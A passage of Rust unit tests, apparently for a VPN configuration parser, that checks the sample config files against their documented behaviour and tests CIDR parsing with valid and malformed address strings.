            assert!(!e.contains(&K1[..20]), "{e}");
        }
    }

    /// The files in dev/sample-configs behave as their README says.
    #[test]
    fn the_sample_configs() {
        let dir = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../dev/sample-configs");
        let read = |f: &str| std::fs::read_to_string(dir.join(f)).unwrap();
        assert!(parse(&read("proton-like.conf")).unwrap().notes.is_empty());
        let notes = parse(&read("ipv4-only.conf")).unwrap().notes;
        assert_eq!(notes.len(), 2, "{notes:?}");
        assert_eq!(parse(&read("broken.conf")).unwrap_err().to_string(), "line 8: unknown key Endpont in [Peer]");
    }

    #[test]
    fn cidrs() {
        assert_eq!(Cidr::parse("10.0.0.1").unwrap().prefix, 32);
        assert_eq!(Cidr::parse("::").unwrap().prefix, 128);
        assert!(Cidr::parse("0.0.0.0/0").unwrap().is_default());
        for bad in ["", "/0", "10.0.0.1/", "10.0.0.1/-1", "10.0.0.1/+24", "10.0.0.1/a", "host/24"] {
            assert!(Cidr::parse(bad).is_err(), "{bad}");
        }
    }
}
